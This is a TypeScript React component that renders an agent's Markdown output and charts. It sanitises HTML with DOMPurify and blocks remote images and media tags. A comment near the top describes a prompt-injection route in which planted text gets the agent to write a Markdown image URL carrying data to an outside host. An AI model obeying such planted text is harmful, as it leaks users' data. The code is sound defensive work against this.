import DOMPurify from "dompurify";
import { marked } from "marked";
import { useMemo, useRef } from "react";
import type { ChartData } from "../../agent/lib/chart-spec";
import { LazyChart } from "@/components/chart/LazyChart";
import { cn } from "@/lib/utils";

/** Only embedded images load: a remote URL would be fetched on render, so text planted in a
 * document could get the agent to write ![](https://host/?d=<data>) and leak it. */
const LOCAL_SRC = /^(data:image\/|blob:)/i;

DOMPurify.addHook("afterSanitizeAttributes", (node) => {
  // Links open in the system browser (main process denies in-app navigation).
  if (node.tagName === "A") {
    node.setAttribute("target", "_blank");
    node.setAttribute("rel", "noopener noreferrer");
  }
  if (node.tagName === "IMG") {
    const src = node.getAttribute("src") ?? "";
    if (!LOCAL_SRC.test(src)) {
      // Without src nothing is fetched; Chromium shows the alt text instead.
      node.removeAttribute("src");
      node.setAttribute("alt", `[图片：${node.getAttribute("alt") || "外部链接未加载"}]`);
    }
  }
});

const PURIFY = {
  // Other ways markup can load a remote URL.
  FORBID_TAGS: ["video", "audio", "source", "picture", "track", "iframe", "object", "embed", "link", "style"],
  FORBID_ATTR: ["style", "srcset", "background", "poster"],
};

type Segment = { kind: "md"; html: string } | { kind: "chart"; chart: ChartData } | { kind: "code"; text: string };

/** Markdown with ```chart fenced blocks rendered as charts (used by reports). */
export function Markdown({ text, className }: { text: string; className?: string }) {
  // Segments by their source text, kept between renders: while a message streams, only its last
  // segment changes, so earlier markdown isn't re-parsed and a chart keeps the same object (its
  // echarts instance isn't torn down and rebuilt on every token).
  const cache = useRef(new Map<string, Segment>());
  const segments = useMemo<Segment[]>(() => {
    const prev = cache.current;
    const next = new Map<string, Segment>();
    const seg = (key: string, make: () => Segment) => {
      const s = next.get(key) ?? prev.get(key) ?? make();
      next.set(key, s);
      return s;
    };
    const md = (src: string) => seg(`md:${src}`, () => ({ kind: "md", html: render(src) }));
    const out: Segment[] = [];
    const re = /```chart\s*\n([\s\S]*?)```/g;
    let last = 0;
    for (let m = re.exec(text); m; m = re.exec(text)) {
      out.push(md(text.slice(last, m.index)));
      const src = m[1]!;
      out.push(
        seg(`chart:${src}`, () => {
          try {
            return { kind: "chart", chart: JSON.parse(src) as ChartData };
          } catch {
            return { kind: "code", text: src };
          }
        }),
      );
      last = m.index + m[0].length;
    }
    out.push(md(text.slice(last)));
    cache.current = next;
    return out;
  }, [text]);

  return (
    <div className={cn("markdown", className)}>
      {segments.map((s, i) =>
        s.kind === "md" ? (
          <div key={i} dangerouslySetInnerHTML={{ __html: s.html }} />
        ) : s.kind === "chart" ? (
          <div key={i} className="my-3 rounded-lg border bg-card p-3">
            <LazyChart chart={s.chart} />
          </div>
        ) : (
          <pre key={i}>{s.text}</pre>
        ),
      )}
    </div>
  );
}

function render(md: string): string {
  if (!md.trim()) return "";
  return DOMPurify.sanitize(marked.parse(md, { gfm: true, breaks: true }) as string, PURIFY);
}
